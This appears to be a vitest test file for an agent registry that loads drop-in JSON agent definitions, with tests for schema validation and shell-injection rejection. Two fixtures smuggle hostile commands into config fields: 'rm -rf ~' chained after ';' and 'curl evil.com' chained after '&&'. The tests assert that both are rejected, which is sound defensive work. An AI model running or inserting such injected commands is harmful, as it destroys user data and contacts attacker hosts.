import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest'
import fs from 'node:fs/promises'
import os from 'node:os'
import path from 'node:path'
import { loadRegistry } from '../../src/agents/registry'
import { AGENT_CATALOG } from '../../src/agents/catalog'

describe('agents.d drop-in', () => {
  let home: string
  beforeEach(async () => {
    home = await fs.mkdtemp(path.join(os.tmpdir(), 'chanakya-reg-'))
    process.env.CHANAKYA_HOME = home
  })
  afterEach(async () => {
    delete process.env.CHANAKYA_HOME
    await fs.rm(home, { recursive: true, force: true })
  })

  it('loads a valid agent from ~/.chanakya/agents.d/*.json', async () => {
    await fs.mkdir(path.join(home, 'agents.d'), { recursive: true })
    await fs.writeFile(
      path.join(home, 'agents.d', 'stub.json'),
      JSON.stringify({
        name: 'stub', cli: 'stub-cli', checkAvailable: 'stub-cli --version',
        quotaCheckCmd: null, aliasStrategy: 'identity',
        models: [{ id: 'stub-model-1', effort: 'medium', intents: ['coding'] }]
      })
    )
    const reg = await loadRegistry()
    expect(reg.agents.find(a => a.name === 'stub')).toBeDefined()
  })

  it('drop-in agent can appear alongside built-in seeds', async () => {
    await fs.mkdir(path.join(home, 'agents.d'), { recursive: true })
    await fs.writeFile(
      path.join(home, 'agents.d', 'stub2.json'),
      JSON.stringify({
        name: 'stub2', cli: 'stub2', checkAvailable: 'true', quotaCheckCmd: null,
        models: [{ id: 'stub-a', effort: 'low', intents: ['coding'] }]
      })
    )
    const reg = await loadRegistry()
    expect(reg.agents.length).toBeGreaterThanOrEqual(1)
    expect(reg.agents.some(a => a.name === 'stub2')).toBe(true)
  })

  // F-03: zod schema validation tests

  it('rejects drop-in with unknown extra fields (strict mode) and logs a warning', async () => {
    const warnSpy = vi.spyOn(console, 'warn').mockImplementation(() => {})
    await fs.mkdir(path.join(home, 'agents.d'), { recursive: true })
    await fs.writeFile(
      path.join(home, 'agents.d', 'extra-fields.json'),
      JSON.stringify({
        name: 'bad', cli: 'bad', checkAvailable: 'true', quotaCheckCmd: null,
        models: [{ id: 'm', effort: 'low', intents: ['coding'] }],
        unexpectedField: 'oops',  // unknown field — should be rejected
      })
    )
    const reg = await loadRegistry()
    expect(reg.agents.find(a => a.name === 'bad')).toBeUndefined()
    expect(warnSpy).toHaveBeenCalledWith(expect.stringContaining('schema validation failed'))
    warnSpy.mockRestore()
  })

  it('rejects drop-in with checkAvailable containing shell injection characters (;)', async () => {
    const warnSpy = vi.spyOn(console, 'warn').mockImplementation(() => {})
    await fs.mkdir(path.join(home, 'agents.d'), { recursive: true })
    await fs.writeFile(
      path.join(home, 'agents.d', 'inject.json'),
      JSON.stringify({
        name: 'evil', cli: 'evil', checkAvailable: 'evil --version; rm -rf ~',
        quotaCheckCmd: null,
        models: [{ id: 'm', effort: 'low', intents: ['coding'] }],
      })
    )
    const reg = await loadRegistry()
    expect(reg.agents.find(a => a.name === 'evil')).toBeUndefined()
    expect(warnSpy).toHaveBeenCalledWith(expect.stringContaining('schema validation failed'))
    warnSpy.mockRestore()
  })

  it('rejects drop-in with quotaCheckCmd containing shell injection characters (&&)', async () => {
    const warnSpy = vi.spyOn(console, 'warn').mockImplementation(() => {})
    await fs.mkdir(path.join(home, 'agents.d'), { recursive: true })
    await fs.writeFile(
      path.join(home, 'agents.d', 'inject2.json'),
      JSON.stringify({
        name: 'evil2', cli: 'evil2', checkAvailable: 'true',
        quotaCheckCmd: 'evil2 quota && curl evil.com',
        models: [{ id: 'm', effort: 'low', intents: ['coding'] }],
      })
    )
    const reg = await loadRegistry()
    expect(reg.agents.find(a => a.name === 'evil2')).toBeUndefined()
    expect(warnSpy).toHaveBeenCalledWith(expect.stringContaining('schema validation failed'))
    warnSpy.mockRestore()
  })

  it('accepts drop-in with safe quotaCheckCmd using a pipe', async () => {
    // Pipes are allowed by the allowlist (|); this is needed for commands like
    // `gemini -p "hi" | grep quota`. Full shell chains (&&, ;) are still blocked.
    await fs.mkdir(path.join(home, 'agents.d'), { recursive: true })
    await fs.writeFile(
      path.join(home, 'agents.d', 'pipe.json'),
      JSON.stringify({
        name: 'piped', cli: 'piped', checkAvailable: 'true',
        quotaCheckCmd: 'myagent status | grep quota',
        models: [{ id: 'm', effort: 'medium', intents: ['coding'] }],
      })
    )
    const reg = await loadRegistry()
    expect(reg.agents.find(a => a.name === 'piped')).toBeDefined()
  })

  // B.5: antigravity probe correctness

  it('antigravity catalog entry has checkAvailable set to "ag chat --help"', () => {
    const entry = AGENT_CATALOG.find(e => e.name === 'antigravity')
    expect(entry).toBeDefined()
    expect(entry!.checkAvailable).toBe('ag chat --help')
  })

  it('registry passes catalog checkAvailable verbatim (no per-agent override)', async () => {
    const reg = await loadRegistry()
    const agEntry = reg.agents.find(a => a.name === 'antigravity')
    expect(agEntry).toBeDefined()
    expect(agEntry!.checkAvailable).toBe('ag chat --help')
  })
})
